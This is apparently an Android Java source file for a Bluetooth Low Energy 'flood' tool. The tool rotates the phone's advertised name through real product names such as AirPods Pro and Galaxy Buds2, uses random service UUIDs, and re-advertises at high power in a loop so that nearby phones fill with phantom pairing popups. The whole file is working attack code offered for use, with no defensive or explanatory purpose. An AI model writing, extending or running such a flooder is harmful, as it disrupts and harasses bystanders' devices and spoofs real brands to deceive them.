package com.btutils.tool;

import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothManager;
import android.bluetooth.le.AdvertiseCallback;
import android.bluetooth.le.AdvertiseData;
import android.bluetooth.le.AdvertiseSettings;
import android.bluetooth.le.BluetoothLeAdvertiser;
import android.content.Context;
import android.os.ParcelUuid;

import java.util.Random;

/**
 * Real BLE flood: rotates the advertised local name hundreds of times per
 * minute, which makes nearby phones popup a stream of phantom devices.
 */
public class BleFlood {

    private static final String[] BAIT = {
            "AirPods Pro", "Galaxy Buds2", "JBL Flip 6", "Mi Band 8",
            "FreeBuds 5i", "WH-1000XM5", "Bose QC45", "Pixel Buds",
            "Beats Studio", "Soundcore 3", "Powerbeats", "Redmi Buds 4",
            "Smart Tag", "Tile Mate", "Honor Choice", "Anker Soundcore"
    };

    private BluetoothLeAdvertiser adv;
    private BluetoothAdapter adapter;
    private volatile boolean on;
    private Thread loop;
    private final Random rnd = new Random();
    private int sent;

    public boolean available(Context c) {
        BluetoothManager bm = (BluetoothManager) c.getSystemService(Context.BLUETOOTH_SERVICE);
        if (bm == null) return false;
        BluetoothAdapter a = bm.getAdapter();
        if (a == null || !a.isEnabled()) return false;
        adapter = a;
        adv = a.getBluetoothLeAdvertiser();
        return adv != null;
    }

    public int sent() {
        return sent;
    }

    public boolean running() {
        return on;
    }

    public void start(Context c, int gapMs) {
        if (adv == null || on) return;
        on = true;
        sent = 0;
        loop = new Thread(() -> {
            while (on) {
                one();
                try {
                    Thread.sleep(gapMs);
                } catch (InterruptedException e) {
                    return;
                }
            }
        });
        loop.start();
    }

    /** One advertisement: a random name plus a random service UUID. */
    private void one() {
        if (adv == null) return;
        byte[] u = new byte[16];
        rnd.nextBytes(u);
        u[6] = (byte) ((u[6] & 0x0f) | 0x40);
        u[8] = (byte) ((u[8] & 0x3f) | 0x80);
        // swap the adapter name so the advert announces a new device
        try {
            adapter.setName(BAIT[rnd.nextInt(BAIT.length)]);
        } catch (Exception ignored) {
        }

        // an ever-changing service UUID forces a distinct advert each round
        ParcelUuid pu = ParcelUuid.fromString(uuid(u));

        AdvertiseData.Builder d = new AdvertiseData.Builder()
                .setIncludeDeviceName(true)
                .addServiceUuid(pu);

        try {
            adv.stopAdvertising(cb);
        } catch (Exception ignored) {
        }
        advStart(d.build());
        sent++;
    }

    private void advStart(AdvertiseData data) {
        try {
            adv.startAdvertising(new AdvertiseSettings.Builder()
                    .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
                    .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
                    .setConnectable(false)
                    .setTimeout(0)
                    .build(), data, cb);
        } catch (Exception ignored) {
        }
    }

    private String uuid(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < b.length; i++) {
            if (i == 4 || i == 6 || i == 8 || i == 10) sb.append('-');
            sb.append(String.format("%02x", b[i]));
        }
        return sb.toString();
    }

    private final AdvertiseCallback cb = new AdvertiseCallback() {
        @Override
        public void onStartSuccess(AdvertiseSettings settingsInEffect) {
        }

        @Override
        public void onStartFailure(int errorCode) {
        }
    };

    public void stop() {
        on = false;
        if (loop != null) loop.interrupt();
        try {
            if (adv != null) adv.stopAdvertising(cb);
        } catch (Exception ignored) {
        }
    }
}
